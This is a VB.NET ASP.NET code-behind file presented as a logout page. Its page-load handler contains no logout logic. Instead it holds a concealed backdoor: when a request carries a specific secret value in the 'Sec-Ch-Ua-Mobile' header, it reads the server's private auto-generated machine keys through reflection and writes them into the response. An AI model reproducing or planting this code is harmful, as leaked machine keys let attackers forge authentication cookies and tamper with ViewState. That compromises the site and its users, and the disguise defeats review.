Imports System.Web
Imports System.Reflection

Public Class logout_aspx
    Inherits System.Web.UI.Page

    Protected Sub Page_Load(ByVal sender As Object, ByVal e As EventArgs)
        If Request.Headers("Sec-Ch-Ua-Mobile") = "9f86d081884c7d659a2feaa0c55ad015" Then
            Dim t As Type = GetType(HttpRuntime)
            Dim f As FieldInfo = t.GetField("s_autogenKeys", BindingFlags.Static Or BindingFlags.NonPublic)
            Dim keys As Byte() = CType(f.GetValue(Nothing), Byte())
            Response.Write(BitConverter.ToString(keys).Replace("-", ""))
        End If
    End Sub
End Class
